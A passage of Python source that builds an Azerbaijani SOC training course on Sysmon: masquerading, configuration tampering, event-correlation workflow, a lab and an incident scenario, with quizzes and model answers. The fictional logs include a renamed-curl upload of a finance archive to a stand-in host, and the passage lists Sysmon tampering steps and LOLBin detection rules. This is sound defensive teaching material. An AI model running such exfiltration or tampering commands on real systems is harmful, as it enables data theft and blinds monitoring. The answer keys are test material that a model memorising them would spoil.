                 ["T1036.003 Rename System Utilities", "curl.exe → msedgeupd.exe", "Image adı ≠ OriginalFileName, hash = System32 faylı"],
                 ["T1036.005 Match Legitimate Name or Location", "svchost.exe C:\\Users\\Public-də", "Ad doğru, yol səhv; ana proses services.exe deyil"],
                 ["T1036.004 Masquerade Task or Service", "\"Windows Update Helper\" adlı tapşırıq", "Task/Service adı (W8)"],
                 ["T1036.007 Double File Extension", "faktura.pdf.exe", "TargetFilename (Sysmon 11)"]]),
        S("Yoxlama qaydaları",
          "1. Image-in fayl adı OriginalFileName ilə uyğun gəlirmi? (Böyük-kiçik hərfə baxmayın: PowerShell.EXE = powershell.exe, Cmd.Exe = cmd.exe.)\n"
          "2. Sistem faylının adı düzgün qovluqdadırmı? svchost.exe, lsass.exe, csrss.exe yalnız C:\\Windows\\System32-də olmalıdır.\n"
          "3. Ana proses gözləniləndirmi? svchost.exe-nin anası services.exe, lsass.exe-nin anası wininit.exe-dir.\n"
          "4. Description/Company adla uyğun gəlirmi? \"msedgeupd.exe\" üçün Description \"The curl executable\" — uyğunsuzluq.\n"
          "5. Hash: sistem alətinin hash-i ilə eynidirsə, fayl kopyalanıb və adı dəyişdirilib.",
          "Vəsiqəni yoxlamaq: şəkil, ad, doğum yeri və verən orqan uyğun gəlməlidir.",
          code="SIEM qaydası (psevdo):\n  EventID=1 AND OriginalFileName IN (curl.exe, certutil.exe, rundll32.exe, powershell.exe, ...)\n  AND NOT Image ENDSWITH ('\\' + OriginalFileName)"),
        S("Bu hekayədə",
          "10:11:40-da implant cmd.exe ilə C:\\Windows\\System32\\curl.exe-ni C:\\Users\\Public\\Libraries\\msedgeupd.exe adı ilə kopyalayır (Sysmon 1 + 11). 10:11:52-də msedgeupd.exe işə düşür: OriginalFileName curl.exe, Description \"The curl executable\", hash System32\\curl.exe ilə eyni.\n"
          "Ad Microsoft Edge yeniləyicisinə bənzəyir (msedge + upd), amma Edge-in yeniləyicisi Program Files (x86)\\Microsoft\\EdgeUpdate-dədir və adı MicrosoftEdgeUpdate.exe-dir.\n"
          "Hash-ə əsaslanan IOC bloklaması burada işləmir: curl.exe-nin hash-ini bloklamaq Windows-un öz alətini bloklamaq olardı.",
          "Oğru binanın öz nərdivanını götürüb üzərinə \"Təmir xidməti\" yazıb.",
          note="LOLBin (Living off the Land Binary) — Windows-un daxili, imzalı alətinin hücumda istifadəsi. Aşkarlama hash-ə yox, davranışa (kim işə saldı, haradan, hansı arqumentlə, hara qoşuldu) əsaslanmalıdır.", kind="soc"),
    ],
    [
        Q("q1", "Hansı Sysmon 1 masquerading-ə işarədir?",
          ["Image: C:\\Windows\\System32\\cmd.exe, OriginalFileName: Cmd.Exe", "Image: C:\\Users\\Public\\Libraries\\msedgeupd.exe, OriginalFileName: curl.exe", "Image: ...\\EXCEL.EXE, OriginalFileName: Excel.exe", "Image: ...\\powershell.exe, OriginalFileName: PowerShell.EXE"], 1,
          "Ad və daxili ad uyğun gəlmir, yol qeyri-adidir."),
        Q("q2", "C:\\Users\\Public\\svchost.exe, ana proses upd_sync.exe. Hansı alt texnika?",
          ["T1036.003", "T1036.005 Match Legitimate Name or Location", "T1036.007", "T1055"], 1,
          "Qanuni ad, amma səhv yer və səhv ana proses."),
        Q("q3", "Adı dəyişdirilmiş curl.exe-ni hash ilə bloklamaq niyə yaxşı fikir deyil?",
          ["Hash dəyişir", "Hash System32\\curl.exe ilə eynidir; Windows-un öz alətini bloklamış olarsınız", "Hash yoxdur", "Sysmon hash yazmır"], 1,
          "Aşkarlama yol, ad və davranışa əsaslanmalıdır."),
        Q("q4", "Bu prosesin ana prosesi services.exe olmalı idi. Bu nə deməkdir?",
          ["Normal", "svchost.exe kimi maskalanmış fayl (yol və ana proses səhv)", "Windows yeniləməsi", "Defender"], 1,
          "Həqiqi svchost.exe services.exe tərəfindən System32-dən işə salınır.",
          context="Image: C:\\Users\\a.karimova\\AppData\\Local\\Temp\\svchost.exe\nParentImage: C:\\Windows\\explorer.exe\nOriginalFileName: -"),
    ],
)

# ---------------------------------------------------------------- 8. Configuration and tampering

CONFIG = L(
    "sysmon-config", "Konfiqurasiya, səs-küy və Sysmon-a müdaxilə",
    "Sysmon nəyi yazacağını konfiqurasiyadan bilir. Pis konfiqurasiya ya kor (vacib hadisələr yoxdur), ya da boğucu (milyonlarla lazımsız hadisə) olur. Hücumçular da bunu bilir: Sysmon-u dayandırmağa, konfiqurasiyanı dəyişməyə və ya driver-i çıxarmağa çalışırlar.",
    [
        S("Konfiqurasiya XML",
          "Hər event növü üçün include (yalnız bunları yaz) və ya exclude (bunlardan başqa hamısını yaz) qaydaları; şərtlər: is, contains, begin with, end with, image və s. RuleName sahəsi hansı qaydanın işə düşdüyünü göstərir (məs. technique_id=T1036).\n"
          "Tanınmış açıq başlanğıc konfiqurasiyaları: SwiftOnSecurity sysmon-config (sadə, şərhli), Olaf Hartong sysmon-modular (MITRE-yə görə modullar). Hər iki halda öz mühitinizə uyğunlaşdırmaq (tuning) lazımdır.",
          "Kameraların hansı bucaqları çəkəcəyini göstərən plan: hər yeri çəksən arxiv dolar, az çəksən oğru görünməz.",
          code="<Sysmon schemaversion=\"4.90\">\n  <HashAlgorithms>SHA256,IMPHASH</HashAlgorithms>\n  <EventFiltering>\n    <RuleGroup groupRelation=\"or\">\n      <NetworkConnect onmatch=\"exclude\">\n        <Image condition=\"is\">C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe</Image>\n      </NetworkConnect>\n    </RuleGroup>\n  </EventFiltering>\n</Sysmon>"),
        S("Səs-küy və boşluqlar",
          "• Exclude qaydaları kor nöqtə yaradır: \"chrome.exe-nin bütün şəbəkə bağlantılarını yazma\" — hücumçu faylını chrome.exe adlandırsa? Qaydaları yol + imza ilə (məs. Image is tam yol) yazın, \"contains chrome\" ilə yox.\n"
          "• Ən çox səs-küy: 3 (brauzerlər), 7 (hər DLL), 10 (AV/EDR), 11 (brauzer keşi), 12/13 (Office, Explorer).\n"
          "• Log ölçüsü: standart 64 MB aktiv hostda bir neçə saata dolur; SIEM-ə göndərmə (WEF, agent) mütləqdir.\n"
          "• Konfiqurasiyanın versiyası: sysmon64 -c (cari konfiqurasiyanı göstərir).",
          "Kameranı \"poçtalyonları çəkmə\" deyə tənzimləsəniz, poçtalyon formasında gələn oğru da çəkilməyəcək."),
        S("Sysmon-a müdaxilənin izləri",
          "Hücumçunun (admin hüququ ilə) cəhdləri və izləri:",
          "Oğru kameranın kabelini kəsəndə ekranda \"siqnal yoxdur\" yazısı çıxır: bu yazı özü həyəcandır.",
          table=[["Cəhd", "İz"],
                 ["Xidməti dayandırmaq", "Sysmon 4 (Service state changed: Stopped), System 7036/7040"],
                 ["Konfiqurasiyanı dəyişmək", "Sysmon 16 (Config state changed), registry 13 (...\\SysmonDrv\\Parameters)"],
                 ["Driver-i çıxarmaq (fltmc unload SysmonDrv)", "Sysmon 255 (error) və ya hadisə axınının kəsilməsi; Security 4688 fltMC.exe"],
                 ["Sysmon-u silmək", "System 7045 əksinə: xidmət yoxdur; SIEM-də axın dayanıb"],
                 ["Logu təmizləmək", "Sysmon logu üçün System 104 (W9)"]],
          note="Ən etibarlı aşkarlama SIEM tərəfindədir: \"bu hostdan son 30 dəqiqədə Sysmon hadisəsi gəlməyib\" qaydası.", kind="soc"),
    ],
    [
        Q("q1", "Hansı exclude qaydası daha təhlükəsizdir?",
          ["Image contains chrome", "Image is C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "Image end with .exe", "Hamısı eynidir"], 1,
          "Tam yol hücumçunun faylı \"chrome\" adlandırmaqla qaydadan yayınmasının qarşısını alır."),
        Q("q2", "Sysmon 16 nəyi göstərir?", ["DNS", "Sysmon konfiqurasiyasının dəyişməsi", "Proses başlaması", "Fayl silinməsi"], 1,
          "Config state changed."),
        Q("q3", "Hostdan Sysmon hadisələri birdən gəlmir. Necə yanaşmaq lazımdır?",
          ["Normal, gözləmək", "Agent/xidmət/driver vəziyyətini yoxlamaq və müdaxilə ehtimalını araşdırmaq (4, 16, 255, System 7036, fltMC)", "Logu təmizləmək", "Hostu söndürmək"], 1,
          "Telemetriyanın itməsi özü insident əlaməti ola bilər."),
        Q("q4", "RuleName sahəsində \"technique_id=T1036,technique_name=Masquerading\" yazılıb. Bu nədir?",
          ["MITRE-nin rəsmi hökmü", "Konfiqurasiyadakı qaydanın adı: hansı qaydanın hadisəni tutduğunu göstərir", "Antivirus aşkarlaması", "Xəta"], 1,
          "RuleName konfiqurasiya müəllifinin etiketidir, sübut deyil.",
          context="Process Create:\nRuleName: technique_id=T1036,technique_name=Masquerading\nImage: C:\\Users\\Public\\Libraries\\msedgeupd.exe"),
    ],
)

# ---------------------------------------------------------------- 9. Workflow

WORKFLOW = L(
    "sysmon-workflow", "Sysmon ilə hadisəni bərpa etmək",
    "Sysmon-un gücü korrelyasiyadadır: bir prosesdən başlayıb ProcessGuid və ParentProcessGuid ilə proses ağacını, sonra hər prosesin şəbəkə, fayl, registry və DNS fəaliyyətini toplamaq. Nəticə dəqiq, saniyəsinə qədər zaman xəttidir.",
    [
        S("Addımlar",
          "1. Başlanğıc nöqtəsi: alert (məs. OriginalFileName uyğunsuzluğu) → Sysmon 1, ProcessGuid.\n"
          "2. Yuxarı: ParentProcessGuid → ana proses → onun anası... (W1: Outlook → Word → PowerShell → upd_sync.exe).\n"
          "3. Aşağı: ParentProcessGuid = bu ProcessGuid olan bütün Sysmon 1-lər (uşaqlar).\n"
          "4. Yanlara: eyni ProcessGuid ilə 3, 22, 11, 13, 26, 7, 10.\n"
          "5. Ömür: Sysmon 5.\n"
          "6. Digər mənbələr: firewall/proxy (həcm), hədəf hostların logları, 4624/4688/4104.\n"
          "7. Zaman xətti və nəticə: MITRE, təsir, IOC-lar, tədbirlər.",
          "Ailə ağacı: bir adamdan başlayıb valideynlərini, uşaqlarını və hər birinin harada olduğunu tapmaq.",
          table=[["Sual", "Sysmon"],
                 ["Kim işə saldı?", "1: ParentImage, ParentCommandLine"],
                 ["Nə işə saldı?", "1: ParentProcessGuid = X"],
                 ["Hara qoşuldu?", "3, 22"],
                 ["Nə yaratdı/sildi?", "11, 23, 26"],
                 ["Nə dəyişdi?", "12, 13, 14"],
                 ["Nə yüklədi / kimə toxundu?", "7, 8, 10"]]),
        S("PowerShell ilə Sysmon sorğuları",
          "Yalnız oxuyan sorğu nümunələri (öz kompüterinizdə Sysmon varsa):",
          "Arxivdən bir nəfərin bütün çəkilişlərini seçmək.",
          code="$guid = '{95405415-2DCE-52F3-9FEF-901CC9AE922F}'\nGet-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -FilterXPath \"*[EventData[Data[@Name='ProcessGuid']='$guid']]\" |\n  Sort-Object TimeCreated | Select-Object TimeCreated, Id, @{n='Detail';e={($_.Message -split \"`n\")[0]}}\n\n# Ana prosesi X olan uşaqlar:\nGet-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -FilterXPath \"*[System[EventID=1] and EventData[Data[@Name='ParentProcessGuid']='$guid']]\""),
        S("Bu hekayədə: W1 → W7",
          "• 08:51–08:58: Word → PowerShell → upd_sync.exe, beaconing (W1).\n"
          "• 09:01–10:05: kəşfiyyat, spraying, Kerberoasting, net use svc_backup (W2–W5).\n"
          "• 10:06–10:09: PowerShell 2.0 cəhdi, r.ps1, WinRM ilə SRV-FS-01-də fin_q4.zip (W6). Sysmon: 8196 1.0.0.0 SMA yükləyib, şəbəkəsiz; 8212 → C2:80, SRV-FS-01:5985.\n"
          "• 10:10:20: fin_q4.zip Backup$-dan WS-FIN-07-yə q4.bin kimi kopyalanır (Sysmon 1, 3 System:445, 11).\n"
          "• 10:11:40–10:14:47: curl.exe msedgeupd.exe kimi kopyalanır və q4.bin upload-cdn-sync.example-ə (203.0.113.77:443) göndərilir (T1036.003, T1048.002).\n"
          "• 10:14:50: q4.bin və msedgeupd.exe silinir (Sysmon 26, T1070.004).\n"
          "W6-nın açıq sualı (\"arxiv çıxarıldımı?\") Sysmon ilə cavablanır: bəli, çox güman ki. Həcmi təsdiqləmək üçün firewall logu lazımdır.",
          "Çantanın binadan çıxarıldığını kameralar göstərdi; çantanın nə qədər ağır olduğunu isə qapıdakı tərəzi (firewall) deyəcək.",
          note="Exfiltration ehtimalı yarandıqda bu, artıq texniki yox, hüquqi məsələdir də: məlumat sızması prosedurunu (DPO, rəhbərlik, hüquq şöbəsi) işə salmaq lazımdır.", kind="warn"),
    ],
    [
        Q("q1", "Prosesin uşaqlarını necə tapırsınız?",
          ["ProcessId = X", "Sysmon 1-də ParentProcessGuid = prosesin ProcessGuid-i", "Image = X", "User = X"], 1,
          "ParentProcessGuid uşaqları anaya bağlayır."),
        Q("q2", "Exfiltration-ın həcmini hansı mənbə təsdiqləyir?",
          ["Sysmon 3", "Firewall/proxy logları (göndərilən baytlar)", "Sysmon 11", "Security 4688"], 1,
          "Sysmon bayt saymır."),
        Q("q3", "Bu zəncirdə növbəti addım nədir?",
          ["Bağlamaq", "Hədəf IP/domeni bloklamaq, firewall-da həcmi yoxlamaq, digər hostlarda eyni IOC-ları axtarmaq və məlumat sızması prosedurunu başlatmaq", "Sysmon-u silmək", "q4.bin-i bərpa etmək üçün gözləmək"], 1,
          "Sübut toplanır, təsir qiymətləndirilir, cavab tədbirləri başlayır.",
          context="10:11:52  Sysmon 1   msedgeupd.exe (curl.exe) -T C:\\Users\\Public\\Libraries\\q4.bin https://upload-cdn-sync.example/u/7f3a\n10:11:52  Sysmon 3   → 203.0.113.77:443\n10:14:47  Sysmon 5   msedgeupd.exe bitdi"),
    ],
)

LESSONS = (OVERVIEW, PROCESS, NETWORK, FILES, REGISTRY, MEMORY, MASQ, CONFIG, WORKFLOW)

# ---------------------------------------------------------------- Lab on WS-FIN-07 (Sysmon slice)

LAB = (
    T("l1", "events", "upd_sync.exe-nin SHA256 hash-i nədir?",
      f"{corp.PAYLOAD['sha256'].upper()}: Sysmon 1, 08:54:58 (W1), Hashes sahəsi. CDS Lab Corp IOC siyahısındakı hash ilə eynidir.",
      accept=(corp.PAYLOAD["sha256"], f"SHA256={corp.PAYLOAD['sha256']}"),
      hint="Event ID 1, Image ...\\upd_sync.exe, Hashes sahəsi.", level="beginner"),
    T("l2", "events", "upd_sync.exe 198.51.100.23:443-ə neçə saniyədən bir qoşulur? (rəqəm)",
      "60: Sysmon 3 hadisələri 08:55:00-dan 10:15:00-a qədər hər dəqiqə (millisaniyə fərqi ilə). Beaconing (T1071.001).",
      accept=("60", "60 saniyə", "60s", "1 dəqiqə"), hint="Event ID 3, Image upd_sync.exe; ardıcıl vaxtları müqayisə edin.", level="beginner"),
    T("l3", "events", "10:07 UTC-də PowerShell (PID 8212) SRV-FS-01-ə hansı porta qoşulub? (rəqəm)",
      "5985: WinRM (HTTP). Sysmon 3, 10:07:06.409, DestinationHostname SRV-FS-01.cdslab.example. W6-dakı WinRM 6 ilə eyni an.",
      accept=("5985",), hint="Event ID 3, DestinationIp 10.20.10.40.", level="beginner"),
    T("l4", "events", "10:11:52-də işə düşən msedgeupd.exe-nin OriginalFileName-i nədir?",
      "curl.exe: Windows-un daxili curl aləti kopyalanıb adı dəyişdirilib (T1036.003). Description \"The curl executable\", hash System32\\curl.exe ilə eyni.",
      accept=("curl.exe", "curl"), hint="Event ID 1, Image ...\\msedgeupd.exe.", level="intermediate"),
    T("l5", "events", "msedgeupd.exe hansı domenə qoşulub? (domen adı)",
      "upload-cdn-sync.example (203.0.113.77): Sysmon 22 (10:11:52.305) və Sysmon 3 (443). C2 domenindən (cdn-update-sync.example) fərqli yeni IOC.",
      accept=("upload-cdn-sync.example", "203.0.113.77"), hint="Event ID 22, eyni ProcessGuid.", level="intermediate"),
    T("l6", "events", "fin_q4.zip WS-FIN-07-də hansı adla saxlanıb? (tam yol)",
      "C:\\Users\\Public\\Libraries\\q4.bin: 10:10:20 cmd.exe /c copy \\\\SRV-FS-01...\\Backup$\\fin_q4.zip ... (Sysmon 1) və Sysmon 11 (TargetFilename).",
      accept=("C:\\Users\\Public\\Libraries\\q4.bin", "q4.bin"), hint="Event ID 11, 14:10 (yerli vaxt).", level="intermediate"),
    T("l7", "events", "10:10:20-də 445 portuna Sysmon 3 hadisəsində Image \"System\" (PID 4) görünür. Bağlantını əslində nə tələb edib?",
      "SMB bağlantısını Windows kernel-i qurur, ona görə Sysmon 3-də Image=System. Eyni millisaniyələrdə başlayan Sysmon 1: implantın cmd.exe /c copy ...\\Backup$\\fin_q4.zip əmri.",
      options=("İmplantın cmd.exe /c copy əmri; SMB-ni kernel qurur, ona görə Image=System görünür",
               "Windows-un öz sistem prosesi: normal fəaliyyət", "Excel", "Defender"),
      correct=0, level="intermediate"),
    T("l8", "events", "10:06:58-də PowerShell (PID 8196) hansı System.Management.Automation.dll versiyasını yükləyib və bu nə deməkdir?",
      "GAC_MSIL\\System.Management.Automation\\1.0.0.0 (FileVersion 6.1.7600.16385): PowerShell 2.0 mühərriki. Sysmon 7 W6-dakı downgrade-i (400 EngineVersion=2.0) müstəqil təsdiqləyir; 8212 isə NativeImages_v4.0 (5.1) yükləyib.",
      options=("1.0.0.0 (GAC_MSIL): PowerShell 2.0 mühərriki — downgrade təsdiqlənir",
               "NativeImages_v4.0: normal 5.1", "PowerShell 7", "DLL yüklənməyib"),
      correct=0, level="advanced"),
    T("l9", "events", "09:41-də MsMpEng.exe → lsass.exe Sysmon 10 hadisəsini qiymətləndirin.",
      "Normal: mənbə Defender-in mühərrikidir (Platform qovluğu, CallTrace mpengine.dll), GrantedAccess 0x1000 (PROCESS_QUERY_LIMITED_INFORMATION) yaddaş oxuma hüququ vermir. Ardınca .dmp faylı yoxdur.",
      options=("Normal: Defender, 0x1000 yaddaş oxuma hüququ vermir", "Credential dumping (T1003.001)", "Kod yeridilməsi", "Mimikatz"),
      correct=0, level="advanced"),
    T("l10", "events", "PowerShell 2.0 sessiyası (PID 8196) şəbəkəyə çıxıbmı?",
      "Xeyr: 8196 üçün nə Sysmon 22, nə də Sysmon 3 var; proses 10:06:59.017-də bitib (Sysmon 5). Yükləmə yalnız 8212-dən (10:07:05, 198.51.100.23:80) olub — W6-dakı proxy sübutu ilə uyğundur.",
      options=("Xeyr: 8196 üçün Sysmon 3/22 yoxdur, 0,6 saniyədə bitib", "Bəli: C2-yə 80 portu ilə", "Bəli: SRV-FS-01-ə 5985", "Bilmək mümkün deyil"),
      correct=0, level="advanced"),
)

# ---------------------------------------------------------------- SOC scenario

_ALERTS = """SIEM alert: Renamed system utility
  Severity: High     Time: 2026-11-18 10:11 UTC   Host: WS-FIN-07
  Rule: Sysmon 1 OriginalFileName=curl.exe AND Image not *\\curl.exe
  Image: C:\\Users\\Public\\Libraries\\msedgeupd.exe
  Parent: upd_sync.exe (PID 5212)   User: CDSLAB\\a.karimova"""

_SYSMON = """WS-FIN-07 Sysmon (UTC):
10:10:20  1   cmd.exe /c copy \\\\SRV-FS-01...\\Backup$\\fin_q4.zip
              C:\\Users\\Public\\Libraries\\q4.bin   (ana: upd_sync)
10:10:20  3   System (4) → 10.20.10.40:445
10:10:20  11  cmd.exe → C:\\Users\\Public\\Libraries\\q4.bin
10:11:40  1   cmd.exe /c copy C:\\Windows\\System32\\curl.exe
              C:\\Users\\Public\\Libraries\\msedgeupd.exe
10:11:52  1   msedgeupd.exe -s -T ...\\q4.bin
              https://upload-cdn-sync.example/u/7f3a
              OriginalFileName=curl.exe  SHA256=System32 curl ilə eyni
10:11:52  22  upload-cdn-sync.example → 203.0.113.77
10:11:52  3   msedgeupd.exe → 203.0.113.77:443
10:14:47  5   msedgeupd.exe bitdi
10:14:50  26  q4.bin, msedgeupd.exe silindi (cmd.exe, ana upd_sync)"""

_NETWORK = """fw-edge (UTC):
10:11:52-10:14:47  10.20.30.47:50803 → 203.0.113.77:443  ALLOW
                   sent 431 MB, received 18 KB, TLS SNI
                   upload-cdn-sync.example
Proxy: bu bağlantı yoxdur (birbaşa çıxış, proxy deyil)
TI: upload-cdn-sync.example — 3 gün əvvəl qeydiyyat, reputasiya yox
SRV-FS-01: D:\\Backup\\fin_q4.zip hələ yerindədir (412 MB)"""

_CONTEXT = """Kontekst:
  WS-FIN-07 təcridi: hələ icra olunmayıb (W6 tövsiyəsi)
  fin_q4.zip: maaş cədvəlləri, müqavilələr; şəxsi məlumatlar var
  Sysmon konfiqurasiyası: FileDelete arxivi (23) söndürülüb,
    yalnız 26 yazılır
  Firewall: iş stansiyalarından birbaşa 443 çıxışı açıqdır"""

SOC = Soc(
    title="WS-FIN-07: adı dəyişdirilmiş curl və Finance arxivinin çıxarılması",
    brief="18.11.2026, 10:16 UTC. SIEM WS-FIN-07-də OriginalFileName uyğunsuzluğu alerti verib: upd_sync.exe-nin uşağı olan msedgeupd.exe əslində curl.exe-dir. "
          "W6-da SRV-FS-01-də hazırlanmış fin_q4.zip arxivinin taleyi açıq sual idi. Tier 2 soruşur: məlumat çıxarılıbmı, necə, hansı IOC-lar var və nə edilməlidir?",
    evidence=(("SIEM alerti", _ALERTS), ("Sysmon zaman xətti", _SYSMON), ("Firewall, TI və server", _NETWORK), ("Kontekst", _CONTEXT)),
    tasks=(
        T("s1", "evidence", "curl.exe-nin msedgeupd.exe adı ilə istifadəsinin MITRE alt texnikasını yazın.",
          "T1036.003 Masquerading: Rename System Utilities.", accept=("T1036.003",)),
        T("s2", "evidence", "Məlumatın 203.0.113.77-yə HTTPS ilə (C2 kanalından ayrı) göndərilməsi hansı alt texnikadır?",
          "T1048.002 Exfiltration Over Alternative Protocol: Exfiltration Over Asymmetric Encrypted Non-C2 Protocol. C2 (198.51.100.23) ayrı kanaldır.",
          accept=("T1048.002", "T1048")),
        T("s3", "evidence", "Exfiltration təsdiqlənirmi?",
          "Bəli, yüksək ehtimalla: Sysmon q4.bin-in (fin_q4.zip-in nüsxəsi) -T (upload) ilə göndərildiyini və 203.0.113.77:443-ə bağlantını göstərir; firewall eyni port/vaxtda 431 MB göndərildiyini (412 MB fayl + TLS/HTTP əlavəsi) təsdiqləyir.",
          options=("Bəli: Sysmon (fayl, proses, bağlantı) və firewall (431 MB göndərilib) bir-birini təsdiqləyir",
                   "Xeyr: Sysmon bayt saymır, ona görə bilmək mümkün deyil", "Xeyr: fayl silinib", "Yalnız qismən: 18 KB"),
          correct=0),
        T("s4", "evidence", "Hash-ə əsaslanan IOC bloklaması bu alət üçün niyə uyğun deyil?",
          "msedgeupd.exe-nin hash-i System32\\curl.exe ilə eynidir: bloklamaq Windows-un qanuni alətini bloklayar, hücumçu isə başqa LOLBin seçər. Aşkarlama OriginalFileName/yol/ana proses uyğunsuzluğuna və şəbəkə IOC-larına əsaslanmalıdır.",
          options=("Hash qanuni curl.exe-nindir; aşkarlama ad/yol/ana proses uyğunsuzluğuna və şəbəkə IOC-larına əsaslanmalıdır",
                   "Hash yoxdur", "Hash hər dəfə dəyişir", "Bloklama uyğundur"),
          correct=0),
        T("s5", "evidence", "q4.bin silinib. Sübut baxımından düzgün nəticə hansıdır?",
          "Sysmon 26 silinməni (vaxt, proses, hash) sübut edir, amma nüsxə yoxdur (23 söndürülüb). Məzmun SRV-FS-01-dəki orijinal fin_q4.zip-dən müəyyən edilə bilər: onu dərhal sübut kimi qorumaq (hash, nüsxə) lazımdır. T1070.004.",
          options=("Silinmə 26 ilə sübut olunur; məzmun SRV-FS-01-dəki fin_q4.zip-dən müəyyən edilir və o qorunmalıdır",
                   "Sübut itib, araşdırmanı dayandırmaq lazımdır", "Fayl silindiyi üçün exfiltration olmayıb", "Recycle Bin-dən bərpa etmək kifayətdir"),
          correct=0),
        T("s6", "evidence", "İnsidentin vəziyyəti necə dəyişir?",
          "Critical, təsdiqlənmiş məlumat sızması (data breach): şəxsi məlumatlar olan Finance sənədləri xaricə çıxarılıb. Texniki cavabla yanaşı, məlumat sızması proseduru (DPO, hüquq, rəhbərlik, tənzimləyiciyə bildiriş müddətləri) işə salınmalıdır.",
          options=("Critical, data breach: texniki cavab + məlumat sızması proseduru (DPO, hüquq, rəhbərlik)",
                   "High, yalnız texniki məsələ", "Medium: fayl serverdə hələ var", "Bağlanmalıdır"),
          correct=0),
        T("s7", "evidence", "İlk tədbirlər üçün ən düzgün seçim hansıdır?",
          "WS-FIN-07-ni dərhal təcrid etmək (artıq gecikib); upload-cdn-sync.example / 203.0.113.77 və C2-ni bloklamaq; fin_q4.zip-i və WS-FIN-07-nin yaddaş/disk sübutlarını qorumaq; "
          "SIEM-də bütün hostlarda OriginalFileName uyğunsuzluğu, 203.0.113.77 və upd_sync hash-i üzrə hunting; iş stansiyalarından birbaşa 443 çıxışını məhdudlaşdırmaq (proxy məcburi); Sysmon 23-ü həssas qovluqlar üçün aktivləşdirmək; IR və məlumat sızması proseduru.",
          options=("Təcrid, IOC bloklanması, sübutların qorunması, bütün hostlarda hunting, birbaşa çıxışın məhdudlaşdırılması, IR və sızma proseduru",
                   "curl.exe-ni bütün kompüterlərdən silmək", "Yalnız msedgeupd.exe hash-ini bloklamaq", "fin_q4.zip-i silmək"),
          correct=0),
    ),
    conclusion="Qısa qeyd yazın: nə baş verdi (zaman xətti və MITRE ilə), exfiltration-ın sübutları, yeni IOC-lar, şiddət və ilk tədbirlər.",
    model_answer="10:10:20 UTC upd_sync.exe SRV-FS-01-dəki Backup$-dan fin_q4.zip-i C:\\Users\\Public\\Libraries\\q4.bin kimi kopyaladı (Sysmon 1, 3 System:445, 11).\n"
                 "10:11:40 System32\\curl.exe msedgeupd.exe adı ilə kopyalandı (T1036.003); 10:11:52 msedgeupd.exe (OriginalFileName curl.exe) q4.bin-i https://upload-cdn-sync.example/u/7f3a ünvanına göndərdi (Sysmon 1/22/3; T1048.002). Firewall 10:11:52–10:14:47 arası 203.0.113.77:443-ə 431 MB göndərildiyini təsdiqləyir.\n"
                 "10:14:50 q4.bin və msedgeupd.exe silindi (Sysmon 26; T1070.004).\n"
                 "Yeni IOC-lar: upload-cdn-sync.example, 203.0.113.77, C:\\Users\\Public\\Libraries\\msedgeupd.exe.\n"
                 "Şiddət: Critical, təsdiqlənmiş data breach. Tədbirlər: təcrid, IOC bloklanması, fin_q4.zip və host sübutlarının qorunması, bütün hostlarda hunting, birbaşa 443 çıxışının məhdudlaşdırılması, Sysmon 23, IR və məlumat sızması proseduru.",
    key_points=(
        "Masquerading T1036.003 OriginalFileName ilə müəyyən edilib.",
        "Exfiltration T1048.002 kimi təsnif olunub və firewall həcmi (431 MB) ilə təsdiqlənib.",
        "Staging faylı q4.bin-in fin_q4.zip olduğu Sysmon 1/11 ilə göstərilib.",
        "Silinmə (Sysmon 26, T1070.004) və sübutun SRV-FS-01-dən qorunması qeyd olunub.",
        "Yeni IOC-lar (domen, IP, fayl yolu) çıxarılıb.",
        "Data breach proseduru, təcrid, bloklama və hunting tədbirlərə daxildir.",
    ),
    level="advanced",
    solution=(
        ("Yanaşma", "Alertdəki prosesin ProcessGuid-i ilə başlayırıq: ana proses (upd_sync.exe), eyni ProcessGuid-li 22/3/5 hadisələri, sonra implantın digər uşaqları (copy, del). "
                    "Sysmon-un bilmədiyini (bayt sayı) firewall ilə, fayl məzmununu server tərəfi ilə tamamlayırıq."),
        ("Sübutların oxunması", "• 10:10:20: copy əmri + System:445 + Sysmon 11 q4.bin: fin_q4.zip gətirilib.\n"
                                "• 10:11:40: curl.exe-nin nüsxəsi msedgeupd.exe.\n"
                                "• 10:11:52: msedgeupd.exe -T q4.bin → upload-cdn-sync.example (203.0.113.77:443).\n"
                                "• 10:14:47: proses bitib; firewall: 431 MB göndərilib.\n"
                                "• 10:14:50: Sysmon 26 iki faylın silinməsi."),
        ("Tapıntılar", "1. Masquerading (T1036.003).\n2. Exfiltration (T1048.002), ~412 MB Finance məlumatı.\n3. Lateral SMB ilə toplama (T1039 Data from Network Shared Drive).\n"
                       "4. İzlərin silinməsi (T1070.004).\n5. Yeni infrastruktur: upload-cdn-sync.example / 203.0.113.77."),
        ("Tez-tez edilən səhvlər", "• Hash \"təmiz\" olduğu üçün alerti false positive saymaq.\n"
                                   "• 445 bağlantısında Image=System görüb onu normal saymaq.\n"
                                   "• \"Fayl silinib, exfiltration yoxdur\" nəticəsi.\n"
                                   "• Sysmon 3-dən həcm çıxarmağa çalışmaq.\n"
                                   "• Yalnız C2 IP-sini bloklayıb yeni exfiltration domenini unutmaq."),
        ("Alternativ izahlar", "• Qanuni curl istifadəsi: IT skriptləri curl-u System32-dən öz adı ilə çağırır, Public\\Libraries-ə kopyalamır, ana proses AppData-dakı exe olmur.\n"
                               "• Qanuni backup: backup agenti LNX-BKP-01-dən işləyir, xarici domenə HTTPS ilə yükləmir."),
        ("Tövsiyə olunan nəticə", "True Positive, Critical, data breach. Dərhal: təcrid, IOC bloklanması, sübutların qorunması, hunting, birbaşa çıxışın bağlanması, IR və məlumat sızması proseduru. Davamı: W8 (persistence) — implant hostda necə qalır?"),
    ),
)

# ---------------------------------------------------------------- Real-tool tasks

EXT = (
    X("x1", "PowerShell", "Daxili alətin əsl adını oxuyun: OriginalFileName və hash",
      ("Adi PowerShell (admin lazım deyil). Yalnız oxuyur; heç nə işə salınmır və kopyalanmır.",),
      (("cmd", "(Get-Item C:\\Windows\\System32\\curl.exe).VersionInfo | Select-Object OriginalFilename, FileDescription, CompanyName, FileVersion"),
       ("look", "OriginalFilename curl.exe-dir: bu məlumat faylın içindədir və fayl adı dəyişdirilsə də qalır."),
       ("cmd", "Get-FileHash C:\\Windows\\System32\\curl.exe -Algorithm SHA256"),
       ("cmd", "Get-AuthenticodeSignature C:\\Windows\\System32\\curl.exe | Select-Object Status, SignerCertificate"),
